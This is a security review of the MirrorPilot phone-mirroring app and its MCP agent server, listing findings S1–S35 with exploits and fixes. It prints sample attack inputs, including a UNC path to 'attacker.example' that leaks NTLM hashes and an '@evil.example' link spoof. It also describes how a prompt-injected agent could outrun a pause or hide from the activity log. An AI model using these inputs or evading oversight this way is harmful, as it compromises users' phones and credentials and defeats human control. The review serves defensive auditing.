# Security review: maturity build

Scope: the whole MirrorPilot codebase at `b0272f5` (v0.8.0). That covers the MCP server and agent controls, adb and shell command building, the fast-input channel and local ports, secrets, how binaries are found, the install and uninstall scripts, `build.rs`, dependencies and `unsafe` code. Findings are measured against the threat model in [SECURITY.md](../../SECURITY.md). Anything that file calls "expected behaviour" (for example, anyone running as your Windows user can control your phones) is not a finding.

Line numbers refer to `b0272f5`.

**Already fixed in the uncommitted work in the main checkout, not repeated here:**
- `capture_screenshot`'s `out_path` is limited to the screenshots folder.
- Custom PINs in Unlock steps are DPAPI-encrypted and hidden from agents and exports.
- A phone-side app that grabs `monkey --port` first is detected, and the `pkill` pattern for leftover monkeys is fixed.

## Summary

| ID | Severity | Finding | Status |
| :-- | :-- | :-- | :-- |
| S1 | High | Pausing agents or changing permissions doesn't stop an agent's automation that is already running; `repeat` is unbounded | Fixed (`fe96a11`) |
| S2 | Medium | `install_apk` accepts any path, including UNC/WebDAV (leaks the NTLM hash, probes for files) | Fixed (`fe96a11`) |
| S3 | Medium | The fast-input forward and `monkey --port` are left running after MirrorPilot closes, open to anyone | Fixed (`112a8d2`) |
| S4 | Low | Predictable fast-input port, which a web page can reach; port picking can silently steal another phone's forward | Fixed (`112a8d2`) |
| S5 | Low | `run_automation` ignores the "Control phones" switch; an empty or partial name runs some automation | Fixed (`fe96a11`, `17a7433`) |
| S6 | Low | The activity log can be hidden (test client name) or bloated (unbounded fields) | Fixed (`fe96a11`) |
| S7 | Low | Unticking the last allowed phone silently means "all phones" | Fixed (`17a7433`) |
| S8 | Low | `list_automations` shows serials of phones outside the allow-list and the text of TypeText steps; `doctor` counts all phones | Deferred |
| S9 | Low | A PIN or note is saved in plain text when DPAPI fails, or when the typed text starts with `dpapi:` | Fixed (`977866f`) |
| S10 | Low | "Copy PIN" puts the PIN on the clipboard, into clipboard history and the cloud clipboard | Fixed (`a2f394d`) |
| S11 | Low | The CLI takes PINs as arguments, so they end up in PowerShell history | Fixed (`3dddb7c`) |
| S12 | Low | UI dumps (full screen text) are left on the phone at one fixed path, and concurrent callers race on it | Fixed (`977866f`) |
| S13 | Low | The PATH search accepts empty or relative entries, so scrcpy can run an `adb.exe` from the current folder | Fixed (`977866f`) |
| S14 | Low | The data folder falls back to a shared temp path, or a relative path | Fixed (`977866f`) |
| S15 | Low | A reused PID can get an unrelated process closed or killed | Fixed (`977866f`) |
| S16 | Low | A crafted saved picture causes a huge allocation or `u32` overflow in the matcher | Fixed (`bb2f0e8`) |
| S17 | Low | Wireless setup trusts the IP the phone reports and copies the saved PIN to it | Partly fixed (`977866f`) |
| S18 | Low | Hardening: package names can start with `-`; tabs and control characters in typed text; `u32` overflow in centre maths | Fixed (`977866f`) |
| S19 | Info | `uninstall.ps1`'s recursive data delete has no guard rails | Fixed (`9205c97`) |
| S20 | Info | `extra_args` from `config.json` reach scrcpy unchanged (`--record=<any file>`) | Accepted; the restore path is S26 |
| S21 | Info | A missing `agent_permissions.json` means everything is allowed | Accepted (documented) |
| S22 | Info | Recording keystrokes saves typed passwords in plain text in `automations.json` | Deferred |
| S23 | Info | Text from apps on the phone reaches agents unfiltered (prompt-injection path) | Accepted (documented) |
| S24 | Info | Start/stop race in the keyboard-hook thread | Deferred |
| S25 | Info | Dependencies and `unsafe` code | No action needed |
| S26 | Medium | A restored backup brings in `extra_args`, so a shared backup can make every mirror record (S20's premise no longer held) | Fixed (unreleased) |
| S27 | Low | A PNG whose header claims a huge size aborts the process; saved through a backup, it crashes every picture step | Fixed (unreleased) |
| S28 | Low | Imported and restored automations keep their schedule and start on every phone without a click | Fixed (unreleased) |
| S29 | Low | With Ask me first set to Control phones only, `run_automation` isn't asked | Fixed (unreleased) |
| S30 | Low | `list_runs` shows phones outside the allow-list in failed-step messages, and its phone filter reveals whether one took part | Fixed (unreleased) |
| S31 | Low | A queued Ask me first request is armed the moment it moves onto the card, so a double-click can approve it | Fixed (unreleased) |
| S32 | Low | The `open_url` prompt can hide the real site behind a long `user@` part | Fixed (unreleased) |
| S33 | Low | "Copy report" keeps old serials, pairing and connect addresses, mDNS names and IPv6 addresses | Fixed (unreleased) |
| S34 | Info | Crash reports keep the raw panic message, their "Copy report" isn't scrubbed, and the log's quote redaction misses backticks and escaped quotes | Fixed (unreleased) |
| S35 | Info | SECURITY.md doesn't mention the update check, or that Ask me first can't stop an agent with its own file tools | Fixed (unreleased) |

## Findings

### S1: Pausing doesn't stop an automation an agent already started (High)

- **Where:**
  - `src/mcp.rs:370-375` checks pause and permissions once per call.
  - `src/mcp.rs:605-621`: `run_automation` gets a fresh `cancel` flag that nothing ever sets, and `repeat` (`u64` truncated to `u32`) comes straight from the agent.
  - `src/automation.rs:768-770`: a `Wait` step sleeps without checking the cancel flag.
- **Exploit:** a prompt-injected agent calls `run_automation {"name":"…","repeat":4000000000}`, or runs an automation with a long Watch picture step. The user clicks **Take over**, and the AI Agents page says every action is refused. But the taps, typing and unlocks keep going on every allowed phone until the run ends.
  - The stdio loop is single-threaded, so nothing can cancel the run except killing the process.
  - The activity log is written only when the call returns, so the run doesn't appear there while it's going.
  - Turning off **Install apps & run automations**, or narrowing the phone list, mid-run is ignored too.
- **Fix:**
  - A watcher thread in `mcp.rs` re-checks `is_agent_paused()` and `load_permissions()` about every 250 ms during `run_automation`, and sets `cancel` when either stops allowing the run.
  - Make `Wait` sleep in short slices that check `cancel`.
  - Cap `repeat` for agents (1–100).
  - Return a clear `PAUSED_BY_HUMAN` result when a run is stopped this way.

- **Status: fixed in `fe96a11`.** A watcher thread re-checks pause and permissions every 250 ms (`should_stop`, tested). `Wait` sleeps in 100 ms slices that check the cancel flag, and the agent's `repeat` is clamped to 1–100. A stopped run returns `PAUSED_BY_HUMAN`, `NOT_PERMITTED` or `PHONE_NOT_ALLOWED`. **Limit:** steps that wait on their own timeout (Wait for text, Tap picture) stop at the next step boundary, not mid-step. Those timeouts are set by the user, since agents can't edit automations.

### S2: `install_apk` accepts any path (Medium)

- **Where:** `src/mcp.rs:590-598` hands the agent's `apk_path` straight to `broadcast_install_apk` (`src/lib.rs:2792`). That calls `is_file()` and then `adb install -r <path>`.
- **Exploit:** an agent that is allowed to install calls `install_apk {"apk_path":"\\\\attacker.example@SSL\\x\\a.apk"}`.
  - `is_file()` makes Windows authenticate over SMB or WebDAV to that host, which hands over the user's NetNTLMv2 hash. That breaks the "local only" promise.
  - The "APK file not found" reply also lets an agent test whether any path on the PC exists.
  - Relative paths resolve against the AI app's working folder.
- **Fix:**
  - In `mcp.rs`, before touching the file system, accept only absolute paths on a local drive letter (`Prefix::Disk` or `Prefix::VerbatimDisk`) that end in `.apk` and contain no `..`.
  - Refuse UNC, device (`\\.\`) and relative paths with `APK_PATH_NOT_ALLOWED`.

- **Status: fixed in `fe96a11`** (`check_apk_path`, tested against UNC, `\\?\UNC\`, `\\.\`, `\\?\GLOBALROOT`, relative paths and `..`). **Limit:** a mapped network drive letter (`Z:` pointing at a share) is still a drive-letter path and is accepted.

### S3: The fast-input channel outlives MirrorPilot (Medium)

- **Where:**
  - `src/sync.rs:888-956`: `MonkeyConn::try_connect` runs `adb forward tcp:2860x tcp:1080` plus a child `adb shell monkey --port 1080`.
  - `src/sync.rs:1029-1044`: `Drop` cleans up both.
  - The per-phone workers live in a `static` (`src/sync.rs:181`), so `Drop` never runs at exit. The GUI has no `on_exit`.
- **Exploit:** after the user closes MirrorPilot with Group Control or game keys on, three things stay behind:
  - The `adb.exe` child process (Windows doesn't kill children).
  - The forward on `127.0.0.1`.
  - Monkey on the phone, waiting for its next client.

  Any app on the phone (port 1080 on the phone's loopback), any process on the PC, and any other Windows session (port `2860x`) can then tap, type and press keys without a password until the phone disconnects. The first-client check that was just added doesn't help, because MirrorPilot is no longer connected.
- **Fix:**
  - Add `sync::shutdown()`, which drops all workers so `Drop` runs, and call it from the GUI's `eframe::App::on_exit`.
  - In `Drop`, also stop monkey on the phone.
  - At start, clear leftover forwards in MirrorPilot's port range.

- **Status: fixed in `112a8d2`.** `sync::shutdown()` drops every worker, so each connection's `Drop` sends `quit`, kills the adb child, removes the forward and stops monkey on the phone. It waits at most about 2 s. The GUI calls it from `on_exit` and again after `run_native` returns. Before the first fast input of a run, leftover forwards to `tcp:1080` in MirrorPilot's port range are removed. Checked on the `emulator-5554` test emulator with the ignored test `shutdown_closes_fast_input`: no forward and no monkey were left, 3 runs out of 3. **Not covered:** a hard kill of the GUI (Task Manager) still leaves the channel open until the next start, which cleans it up. A job object would close that gap.

### S4: Predictable fast-input port and silent rebind (Low)

- **Where:** `src/sync.rs:872-884`. The port is `28600 + hash(serial) % 300`. If no port in the range is free, it returns one anyway, and `adb forward` without `--no-rebind` silently moves an existing forward to the other phone.
- **Exploit:**
  - Monkey's line protocol ignores HTTP headers as unknown commands, so a web page can `fetch()` `press …`/`tap …` lines to all 300 ports whenever monkey has no client (after S3, or during the connect window).
  - When the range is full, Group Control input meant for phone A goes to phone B.
- **Fix:** pick a random free port, pass `--no-rebind`, and give up (fall back to `adb shell input`) instead of reusing a busy port.

- **Status: fixed in `112a8d2`.** The port range is 28600–29599, the search starts at a random point, there's no reuse when the range is full (fast input falls back to `adb shell input`), and the forward uses `--no-rebind`.

### S5: `run_automation` ignores "Control phones" (Low)

- **Where:**
  - `src/agents.rs:45` classes `run_automation` as `InstallOrAutomation` only, but its steps unlock with the saved PIN, tap, type and open links.
  - The name lookup at `src/mcp.rs:607-611` falls back to `contains`, so `""` or `" "` runs the first automation in the list.
- **Exploit:** the user turns off **Control phones** but leaves **Install apps & run automations** on. An agent runs `run_automation {"name":""}`, which unlocks every allowed phone and opens a site.
- **Fix:**
  - `run_automation` also needs Control. Refuse with the Control `NOT_PERMITTED` message when that switch is off.
  - Refuse empty names, and require an exact id or name match (case-insensitive). If there is no exact match, return the close matches in the error.

### S6: The activity log can be hidden or bloated (Low)

- **Where:**
  - `src/mcp.rs:747-749` skips logging every `tools/call` from a client named `mirrorpilot-connection-test`. Any client can claim that name. The GUI's connection test only sends `initialize` and `tools/list`.
  - `client` and `tool` have no length limit (`src/mcp.rs:759-766`), and each append re-reads the whole file.
- **Exploit:** an agent introduces itself as `mirrorpilot-connection-test` and acts without anything showing on the AI Agents page.
- **Fix:**
  - Log every `tools/call` whatever the client name. Keep hiding the test client only from the connected-apps list.
  - Cap `client` and `tool` at 64 characters.

### S7: Unticking the last allowed phone means "all phones" (Low)

- **Where:** `src/bin/mirrorpilot-gui/agents_page.rs:532-538`. An empty `only_serials` means every phone (`src/agents.rs:89-91`).
- **Exploit:** the user allowed only phone A, then unticks A, meaning "none". Agents can now use every phone, including ones connected later.
- **Fix:** don't allow unticking the last phone. Show a hint to use **Pause** or turn off **Control phones** to block all phones, or switch back to "All phones".

### S8: `list_automations` reveals more than the allow-list (Low, deferred)

- **Where:**
  - `src/mcp.rs:462-473` returns `excluded_serials`, which can name phones outside the allow-list, and the full text of TypeText steps. Users may store passwords there.
  - `doctor` counts all phones.
- **Why deferred:** the fix belongs in the same lines as the uncommitted change in the main checkout that hides Unlock PINs from `list_automations`. Doing it now would cause a merge conflict. Do it after that work is committed: filter `excluded_serials` to allowed phones, and count only allowed phones in `doctor`. Masking TypeText needs a product decision (a "secret" flag on the step).

### S9: PIN saved in plain text when DPAPI fails (Low)

- **Where:**
  - `src/lib.rs:480-517`: `encrypt_note_dpapi` returns the plain text when `CryptProtectData` fails.
  - `save_config_to` (`src/lib.rs:603`) writes it to `config.json`. Meanwhile the GUI says the note is "encrypted for your Windows account".
  - A typed note that starts with `dpapi:` is stored as-is (`src/lib.rs:486`) and then can't be read back.
- **Exploit:** on a profile where DPAPI isn't available (no loaded profile, a broken master key, some roaming setups), PINs sit in clear text in `config.json` and its backups.
- **Fix:**
  - `save_config_to` refuses to save (returns an error, which the GUI shows) when a note didn't come back encrypted.
  - Notes that start with `dpapi:` are always encrypted.
  - The signatures of `encrypt_note_dpapi`/`decrypt_note_dpapi` stay unchanged, because the uncommitted PIN work calls them.

- **Status: fixed in `977866f`.** A typed note that starts with `dpapi:` is escaped with a `\u{1}` marker before encryption, so the `dpapi:` prefix on disk always means real encryption. **Follow-up:** several GUI saves (settings in `persist_options`, remembered Wi-Fi hosts, the wireless alias copy) ignore `save_config` errors (`let _ = save_config(..)`). On a PC where DPAPI fails and a note exists, those settings now fail to save without a message. No PIN leaks, but the error should be shown. Separately, the uncommitted Unlock-step PIN work in the main checkout calls `encrypt_note_dpapi` directly and so still falls back to plain text. Apply the same check there once it's committed.

### S10: "Copy PIN" puts the PIN into clipboard history and the cloud (Low)

- **Where:** `src/bin/mirrorpilot-gui/devices.rs:694`, `:801-803` (`ctx.copy_text`).
- **Exploit:** with Windows clipboard history or **Sync across devices** on, the PIN is kept in Win+V and uploaded to the Microsoft cloud clipboard. That breaks "doesn't leave the machine".
- **Fix:**
  - Set the clipboard through Win32 with the `ExcludeClipboardContentFromMonitorProcessing`, `CanIncludeInClipboardHistory=0` and `CanUploadToCloudClipboard=0` formats.
  - Clear it after 30 s if it still holds the PIN.

- **Status: fixed in `a2f394d`.** The PIN is set through Win32 with the three privacy formats and cleared after 30 s if it's still on the clipboard. Checked once on the real clipboard with the ignored test `sets_private_text_and_clears_it`. **Limit:** if the app closes less than 30 s after a copy, the PIN isn't cleared.

### S11: CLI PINs end up in shell history (Low)

- **Where:** `src/bin/mirrorpilot.rs:71-79` (`note <serial> <text>`) and `:317-320` (`unlock --pin <PIN>`).
- **Exploit:** PSReadLine writes every command line, PIN included, in plain text to `ConsoleHost_history.txt`, which roams with the profile.
- **Fix:**
  - Add `--pin-stdin` and `note --stdin`, which read one line from stdin.
  - Keep the old forms working, but say in `--help` that they're saved in shell history.

- **Status: fixed in `3dddb7c`.** `mirrorpilot broadcast unlock --pin-stdin` and `mirrorpilot note <serial> --stdin` read the PIN or note from standard input. The old forms still work, and `--help` warns that they end up in shell history.

### S12: UI dumps left on the phone (Low)

- **Where:** `src/lib.rs:2294`, `:2454`, `:2781` run `uiautomator dump /data/local/tmp/adb_mirror_ui.xml && cat …` and never remove the file.
- **Exploit:**
  - The last screen's text (chats, one-time codes) stays in `/data/local/tmp` for anything else with shell access.
  - The GUI, the MCP server and automations all use the same file name, so concurrent runs read each other's dumps.
- **Fix:** give each call a unique file name (pid plus a counter) and `rm -f` it after `cat`.

### S13: PATH search accepts relative entries (Low)

- **Where:**
  - `src/lib.rs:975-984` (`search_in_path`): an empty PATH entry (a trailing `;`) or `.` gives the relative path `adb.exe`.
  - `src/lib.rs:1707-1709` passes it to scrcpy as `ADB=`, and scrcpy's `CreateProcess` searches the current folder.
- **Exploit:** an AI app starts `mirrorpilot mcp` with an untrusted cloned repository as its working folder, and that repository contains an `adb.exe`. The agent calls `start_mirror`, and scrcpy runs the planted program.
- **Fix:** skip PATH entries that are empty or not absolute.

### S14: The data folder falls back to temp or a relative path (Low)

- **Where:** `src/lib.rs:311-320` and `src/brand.rs:162-166`.
  - Without `LOCALAPPDATA`, the data folder is `%TEMP%\adb-mirror` (`/tmp/adb-mirror` off Windows, shared between users).
  - With `LOCALAPPDATA` empty, the folder is relative to the current directory.
- **Exploit:** another user creates `/tmp/adb-mirror/agent_pause.json` containing `{"paused":false}`, or reads notes, which aren't encrypted off Windows.
- **Fix:** ignore a `LOCALAPPDATA` that is empty or not absolute. Off Windows, use `$XDG_DATA_HOME` or `~/.local/share`. Only then fall back to temp.

### S15: A reused PID can get an unrelated process killed (Low)

- **Where:** `src/lib.rs:1080-1106`. When `QueryFullProcessImageNameW` fails, `is_pid_alive_with_image` returns `true`, so `terminate_scrcpy_pid` (`:1128-1168`) closes or kills whatever process now has that PID.
- **Fix:** return `false` when the image name can't be read, and use a larger buffer.

### S16: A crafted picture causes huge allocations (Low)

- **Where:** `src/imagematch.rs:144-149`: the `mirrorpilot-screen-short-side` text chunk is used without limits. `:316-332` resizes before checking sizes. `:62/:67/:113-117` do `u32` maths on width × height.
- **Exploit:** a shared automation's picture with short side `1` scales the template about 1000×, which means gigabytes of memory, or a wrap and a hang in release builds.
- **Fix:**
  - Clamp the short side to 100–10000.
  - Return "not found" before resizing when the template would be larger than the screen.
  - Use `usize` maths.

### S17: Wireless setup trusts the phone's IP and copies the PIN to it (Low)

- **Where:** `src/lib.rs:1942-1954` takes whatever follows `src` in the phone's `ip route` output. `:1976-1984` copies the USB serial's alias and note (the saved PIN) to `<ip>:5555`.
- **Exploit:** a tampered phone reports another host. MirrorPilot connects to it, and a later Unlock types the saved PIN into whatever device answers there.
- **Fix:** require a valid IPv4 address, and copy only the alias, not the PIN note. The user can re-enter the PIN for the Wi-Fi entry, or it stays reachable through the USB entry.

- **Status: partly fixed in `977866f`.** The phone's address must be a real, usable IPv4 address (`wifi_ip_from_route`, tested). **Not changed:** the note/PIN is still copied to the Wi-Fi entry. Unlock looks PINs up by serial, and the README tells users to save the PIN over USB and then switch to Wi-Fi, so removing the copy would break that. **Follow-up:** copy the note only after `getprop ro.serialno` on `<ip>:5555` matches the USB phone's serial.

### S18: Input hardening (Low)

- **Where:**
  - `validate_package_name` (`src/lib.rs:2034-2048`) allows a leading `-`. A value like `--user` then becomes an option to `am`, `pm` or `monkey`. It still stays a single token, so it's not exploitable today.
  - `escape_adb_input_text` (`src/lib.rs:2066-2081`) passes tabs and other control characters through, which split or garble `input text`.
  - The centre maths `(x1 + x2) / 2` at `src/lib.rs:2415-2416` and `:2773` can overflow on bounds from a hostile phone.
- **Fix:** reject a leading `-` in package and component names, drop control characters (turn tab into a space), and compute `x1 + (x2 - x1) / 2`.

### S19: `uninstall.ps1` data delete has no guard rails (Info)

- **Where:** `uninstall.ps1:99-101` runs `Remove-Item $d -Recurse -Force` on `-DataDir` and `-WindowStateDir` without checking the path.
- **Exploit:** a mistyped `-DataDir C:\Users\me` deletes the whole profile after the "YES" prompt.
- **Fix:** delete only when the folder's leaf name is one of MirrorPilot's own data folder names and it is under `%LOCALAPPDATA%` or `%APPDATA%`. Otherwise refuse with a message.

- **Status: fixed in `9205c97`.** Data is deleted only from folders named `adb-mirror`, `MirrorPilot` or `ADB Mirror` that are inside `%LOCALAPPDATA%` or `%APPDATA%` and aren't links. Anything else is refused before anything changes. Tested against temp folders only.

### S20: `extra_args` from config reach scrcpy unchanged (Info, accepted)

`config.json` can carry `--record=<any file>`. Only the local user, who SECURITY.md trusts, can write it, and no import path brings it in from elsewhere. No change. (Backup and restore later became such a path: see S26.)

### S21: A missing permissions file means everything is allowed (Info, accepted)

`src/agents.rs:105`: this keeps the behaviour from before the switches existed. A new install starts **paused** anyway (`src/lib.rs:418-427`), and only the local user can delete the file. Noted in SECURITY.md.

### S22: Recorded keystrokes are saved in plain text (Info, deferred)

`src/sync.rs:731-775`: recording turns typed keys into `TypeText` steps in `automations.json`, passwords included. Fixing it needs a product decision, such as a "secret" flag encrypted with DPAPI. It goes together with S8.

### S23: Text from the phone reaches agents (Info, accepted)

Screen and UI-tree text from any app goes to agents unchanged. This is inherent to the feature: it's how agents read the screen, and it's a prompt-injection path. Pause and the switches are the control. Noted in SECURITY.md.

### S24: Keyboard-hook thread start race (Info, deferred)

`src/sync.rs:1303-1325`: two quick starts can install two hooks. Both callbacks check the same flags, so this is functional, not a security issue. Left to the Performance and Features work on `sync.rs`.

### S25: Dependencies and `unsafe` (no action needed)

- **Dependencies:**
  - 7 direct and 292 total, all from crates.io with checksums. No git or path dependencies.
  - Not present: crates with well-known advisories (`ring`, `rustls`, `zip`, `time` 0.1, `atty`, `ansi_term`, `serde_yaml`, `idna` < 1.0). `idna` is 1.1.0.
  - `cargo audit` was not available on this machine, so this was checked by hand against known advisories. Running `cargo audit`/`cargo deny` in CI is the recommended follow-up.
- **`unsafe`:** all 35 sites were reviewed (DPAPI, process handles, window enumeration and capture, hooks, the file dialog, DWM, fonts). No memory-safety problems: buffers and strides match, and handles and `LocalFree` are released on every path.
- **Ports:**
  - MirrorPilot opens no listener of its own. The MCP server uses stdio only.
  - The adb server is never started with `-a`.
  - `adb tcpip` runs only when the user asks.
  - The only network exposure is the fast-input forward (S3, S4).

### Checked and found safe

- **Pause and permissions:**
  - Every tool other than the 8 read-only ones is checked for pause and permission on every call. Unknown or differently-cased names count as Control.
  - Pause fails closed: a pause file that can't be read or parsed counts as paused. Permissions fail closed to read-only. Both files are written atomically.
- **Phone allow-list:** checked for `serial`, `serials`, the all-online default, the single-phone default, and `run_automation` targets.
- **Commands built from user or phone text:**
  - `type_text`, `open_url` and the unlock PIN are escaped correctly for `adb shell`. Newlines are stripped, and `open_url` forces `http(s)`.
  - Package names, `browser` and key codes are checked against an allow-list.
  - Serials are always passed as their own argument, never inside a shell string.
- **Group Control channels:**
  - The persistent shell and the monkey socket receive only numbers, constants, or one escaped character.
- **Agent outputs and logs:** `list_devices`, `get_status` and `doctor` expose only `has_note`. Typed text is logged only as a length. MCP `unlock_devices` never sees the PIN.
- **Installers and downloads:**
  - Nothing is downloaded: prerequisites come through `winget install -e --id …`, and there is no zip extraction.
  - `build.rs` does no network access and runs no commands.
  - `install.ps1` is per-user and adds its folder to the end of PATH.
- **Phone data:**
  - The raw screencap parser checks sizes with `checked_mul` against the bytes received.
  - Picture names are cleaned, so they can't climb out of the pictures folder.

## Unreleased features (focused review, 2026-12-12)

A focused, source-only review of the features after 0.8 (Ask me first, the 22 MCP tools, backup and restore, imports with pictures, the update check, crash reports and the app log, run history, the Pictures manager, second screen, the install scripts), from three boundaries: an AI agent over MCP, someone who hands you a file, and the network, phone and logs. S26–S35 are fixed; the rest are open.

### S26: A restored backup brings in `extra_args` (Medium, fixed)

`src/backup.rs` accepted any `config.json` object and wrote it whole, and `extra_args` go to scrcpy unchanged (`src/lib.rs`, after the bit-rate options). Settings is ticked by default and the app has no screen for `extra_args`, so a backup from someone else (`"extra_args":["--record=\\\\host\\share\\x.mkv","--audio-source=mic"]`) silently recorded every mirror, agents' included, and the setting came back on every save. Fix: a restore keeps this PC's own `extra_args` (or none) and adds a note when it left the backup's out. Test: `restore_keeps_my_scrcpy_options_and_turns_schedules_off`.

### S27: A PNG claiming a huge size aborts the process (Low, fixed)

`read_frame` in `src/imagematch.rs` allocated whatever buffer the PNG header asked for; 70 bytes claiming 1,000,000 × 1,000,000 pixels aborted with a failed 1 TB allocation. A backup only checked the PNG signature, so the picture was saved and then crashed the Pictures window and every picture step. Fix: pictures over 16,384 px on a side or 40 million px in all are refused before allocating, and a backup decodes each picture before accepting it. Tests: `a_png_claiming_a_huge_size_is_refused_before_allocating`, `a_picture_claiming_a_huge_size_refuses_the_backup`, `a_picture_claiming_a_huge_size_is_left_out_of_an_import`.

### S28: Imported automations keep their schedule (Low, fixed)

An automation from **From file…**, a paste or a restore kept `schedule_mins`, and the scheduler started it on every online phone without a click (unlock with saved PINs, typing, links). Fix: `parse_import` and the restore turn schedules off and the app says so. Tests: `imported_automations_never_keep_a_schedule` and the S26 test.

### S29: `run_automation` not asked under Control phones (Low, fixed)

`ask_group` puts `run_automation` with installs, so with only **Control phones** (or only **Open links & apps**) ticked, an agent's automation unlocked, tapped, typed and opened links without a prompt, although S5 already counts it as Control for the permission switch. Fix: `AskFirst::asks_for_tool` asks for `run_automation` whenever Control phones or Open links & apps asks too; the AI Agents page says so. Test: `ask_first_is_off_by_default_and_never_for_read_only_tools` (extended).

### S30: `list_runs` shows other phones (Low, fixed)

`list_runs_body` filtered only `phones`; `failed_steps[].message` (and the copy in each phone's `failed`) still named every phone as `serial: why`, and the `serial` filter ran before the scope, so an agent could test whether a phone it may not use took part. Fix: `history::scoped_for` drops failed steps that only went wrong on other phones, replaces their serials with "another phone", recounts `failed_count` and the outcome; a `serial` the agent may not use returns no runs. Test: `agents_only_see_their_phones_in_a_run`. TypeText summaries in step text remain the deferred S8/S22 exposure.

### S31: A queued request skips the button delay (Low, fixed)

The 700 ms delay was measured from when the GUI first saw a request, so a request queued behind another was armed the moment it moved onto the card (or up the waiting list). Fix: the delay counts from the latest of: first seen, moved onto the card, the waiting list's last change of order, and the window coming to the front (`arm_wait` in the GUI's `agents_page.rs`). Test: `buttons_wait_from_the_latest_moment`. Still worth a check in the running app: whether egui keeps keyboard focus on Allow when the next card appears.

### S32: The `open_url` prompt can hide the real site (Low, fixed)

The prompt showed the raw link cut to 200 characters, so `https://accounts.google.com:443;…@evil.example/` read as Google. Fix: `check_agent_url` refuses links with `@` before the first `/` (`URL_NOT_ALLOWED`), both before asking and in the tool itself, and the prompt shows the site first. Test: `links_with_a_user_name_are_refused_and_the_site_is_found`.

### S33: "Copy report" keeps unknown serials and addresses (Low, fixed)

`private_replacements` listed only what was known at that moment (listed, named, noted and mirroring phones, `saved_wifi_hosts`) and `scrub` matched it exactly and case-sensitively, so old serials, pairing `ip:port`, manual connect addresses, mDNS names (`adb-<serial>-<id>._adb-tls-connect._tcp`) and IPv6 addresses reached the report. Fix: `diagnostics::scrub` now, in order, replaces adb's mDNS names (`._adb-tls-connect._tcp`, `._adb-tls-pairing._tcp`, `._adb._tcp`, optional `.local.`) with the phone's stand-in or a new `phone N`; replaces the known values in one pass, ignoring ASCII case (a stand-in isn't matched again); then replaces every IPv6 address (bracketed or not, with zone and port) and IPv4 address (four parts, each a valid octet with no leading zero, not part of a longer dotted number, optional port) with `address N`. The same value keeps one number, and a known address keeps its number with any port. Serials from the run history and `h264_phones` are added to the known list. Version numbers (`36.0.0`, `10.0.26100.2605`), times, backtrace lines and Rust paths stay. Tests: `diagnostics::tests::*` (`version_numbers_stay`, `ipv6_addresses_are_replaced_bracketed_or_not`, `mdns_names_are_replaced`, `rust_paths_and_times_arent_ipv6`, ...).

### S34: Crash reports aren't scrubbed (Info, fixed)

The panic hook wrote the raw panic message, and the crash notice's "Copy report" copied the file as it was. Fix: the hook saves `applog::scrubbed_crash_report_text` (the whole report through `scrub` with the profile folders and user name; no settings or adb calls while panicking), and "Copy report" runs `diagnostics::scrub_private` on a background thread, so known serials and names come out too. `redact_quoted` treats backticks as quotes and skips a closing `"` or `'` escaped with an odd number of backslashes, as `{:?}` writes them. Tests: `saved_crash_reports_leave_out_addresses_but_keep_versions`, `backticks_count_as_quotes`, `an_escaped_quote_inside_a_debug_string_doesnt_end_it`. The app log's own panic line still holds the (quote-redacted) message; it is scrubbed when it goes into "Copy report".

### S35: SECURITY.md is incomplete (Info, fixed)

It said the app only talks to phones through adb, and didn't say that Ask me first relies on the agent having no way to write files. Fix: "How MirrorPilot protects you" describes the optional update check (off by default; GitHub's releases API through `curl.exe`, a fixed User-Agent, version numbers only, nothing downloaded), and the expected-behaviour list says that an AI app with its own file or shell tools runs as the same user and could write the approval files directly.

### Open findings from the same review

- **Info:** "Allow for 5 minutes" covers every allowed phone and is keyed by the MCP process id only; camera `start_mirror` is only asked with "Before every action"; the prompt shows `type_text` as a character count only and doesn't show `display`; two phones whose serials clean up to the same name share a mirror log; `COM¹`-style names pass `is_device_name`.
